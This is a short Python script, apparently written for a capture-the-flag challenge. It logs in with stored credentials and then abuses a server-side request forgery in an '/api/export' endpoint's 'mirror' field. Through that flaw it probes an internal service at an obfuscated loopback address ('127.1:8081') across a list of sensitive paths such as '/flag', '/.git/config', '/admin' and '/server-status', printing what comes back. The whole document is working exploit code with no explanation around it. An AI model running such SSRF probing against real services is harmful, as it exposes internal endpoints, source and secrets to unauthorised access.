from h import S, txt
import json, re
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def ssrf(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    return json.loads(txt(bd))

cands = ["/","/flag","/flag.txt","/api","/api/flag","/api/health","/health","/status","/admin","/robots.txt",
         "/index.html","/readme","/README.txt","/app","/app.py","/source","/static/","/debug","/metrics",
         "/api/v1/flag","/getflag","/internal","/secret","/console","/debug/","/.git/config","/server-status"]
for c in cands:
    r = ssrf("http://127.1:8081"+c)
    m = r.get("mirror_result",{})
    body = m.get("body","")
    print(c, "|", m.get("status"), "|", (body[:300].replace("\n"," ") if body else m.get("error","")[:120]))
